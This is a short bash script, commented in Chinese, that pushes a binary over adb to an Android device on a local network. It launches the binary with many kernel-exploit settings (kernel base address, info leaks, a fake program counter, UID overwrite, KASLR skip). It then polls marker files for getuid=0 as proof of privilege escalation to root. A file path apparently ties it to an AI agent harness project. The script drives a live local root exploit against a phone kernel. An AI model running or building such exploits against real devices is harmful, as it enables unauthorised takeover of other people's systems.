#!/bin/bash
# 在 glfZ 仍在运行的窗口内轮询 marks（避免等它被 timeout 杀掉后才读）
ADB="adb -s 192.168.31.142:5555"; BIN=${BIN:-/data/deepseek_harness_projects/dsh-go-repos/tmp/root/bin/glf.p17}
ENVS="G12_TEXT_BASE=0xffffff8008080000 G12_LEAK_X8=1 G12_LEAK_VERIFY=1 G12_W_TIMEOUT_MS=2000 G12_W_TIMEOUT_ABS=1 G12_RQ_DELAY_MS=50 G12_CLEAN1=1 G12_FX4_VERIFY=1 G12_TRIG_N=1 G12_PARK_SPIN=1 G12_TASK_FROM_CUR=1 G12_R1ONLY=1 G12_R1_PC=0xdead0000000000cc G12_R1_RIGHT=0 G12_PARK_FOREVER=1 G12_NO_EXIT=1 G12_FX2_UID=1 G12_SKIP_SLIDE=1 G12_MARK_SD=1"
wait_up(){ for i in $(seq 1 90); do timeout 8 $ADB connect 192.168.31.142:5555 >/dev/null 2>&1
  U=$(timeout 8 $ADB shell 'cut -d. -f1 /proc/uptime' 2>/dev/null|tr -d '\r'); [ -n "$U" ] && { echo "$U"; return 0; }; sleep 12; done; return 1; }
U0=$(wait_up) || { echo "no device"; exit 0; }
timeout 30 $ADB shell 'rm -f /sdcard/gl_marks.txt' >/dev/null 2>&1
timeout 90 $ADB push $BIN /data/local/tmp/glfZ >/dev/null 2>&1
echo "md5=$(timeout 20 $ADB shell 'md5sum /data/local/tmp/glfZ'|cut -d' ' -f1|tr -d '\r')"
timeout 30 $ADB shell "cd /data/local/tmp && nohup sh -c '$ENVS ./glfZ root >/dev/null 2>&1' >/dev/null 2>&1 &" >/dev/null 2>&1
for k in $(seq 1 40); do
  sleep 6
  U=$(timeout 12 $ADB shell 'cat /data/local/tmp/fx2_uid.txt 2>/dev/null|tr -d "\r"' 2>/dev/null)
M=$(timeout 12 $ADB shell 'cat /sdcard/gl_marks.txt 2>/dev/null' 2>/dev/null|tr -d '\r'|tr '\n' '|')
  [ -n "$U" ] && echo "[t=$((k*6))s] uidfile: $U"
  [ -n "$M" ] && echo "[t=$((k*6))s] marks: ${M: -150}"
  case "$M" in *"fx4 getuid=0"*) echo "*** CRITERION B (getuid) ***"; break;; esac
  case "$U" in *"Uid:"*) echo "*** CRITERION B (proc status) ***"; break;; esac
done
